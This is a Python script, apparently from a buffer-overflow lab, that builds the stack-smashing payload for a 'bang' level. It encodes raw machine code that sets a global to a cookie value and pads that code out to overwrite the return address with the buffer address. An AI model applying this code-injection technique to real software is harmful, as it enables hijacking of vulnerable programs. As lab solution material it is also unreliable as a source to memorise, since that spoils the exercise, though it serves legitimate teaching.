#!/usr/bin/env python3
"""Build the code-injection payload for the bang level."""

from __future__ import annotations

import argparse
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tools"))

from payload_common import (
    BANG,
    DEFAULT_COOKIE,
    GLOBAL_VALUE,
    NORMAL_BUFFER,
    OFFSET_TO_RETURN,
    fill_to,
    little_endian,
    parse_integer,
    push,
    write_hex,
)


parser = argparse.ArgumentParser()
parser.add_argument("--cookie", type=parse_integer, default=DEFAULT_COOKIE)
parser.add_argument("--buffer-address", type=parse_integer, default=NORMAL_BUFFER)
parser.add_argument("--output", type=pathlib.Path, default=pathlib.Path("build/t03-bang.hex"))
args = parser.parse_args()

code = (
    b"\xc7\x05"
    + little_endian(GLOBAL_VALUE)
    + little_endian(args.cookie)
    + push(BANG)
    + b"\xc3"
)
payload = fill_to(code, OFFSET_TO_RETURN) + little_endian(args.buffer_address)
write_hex(args.output, payload)
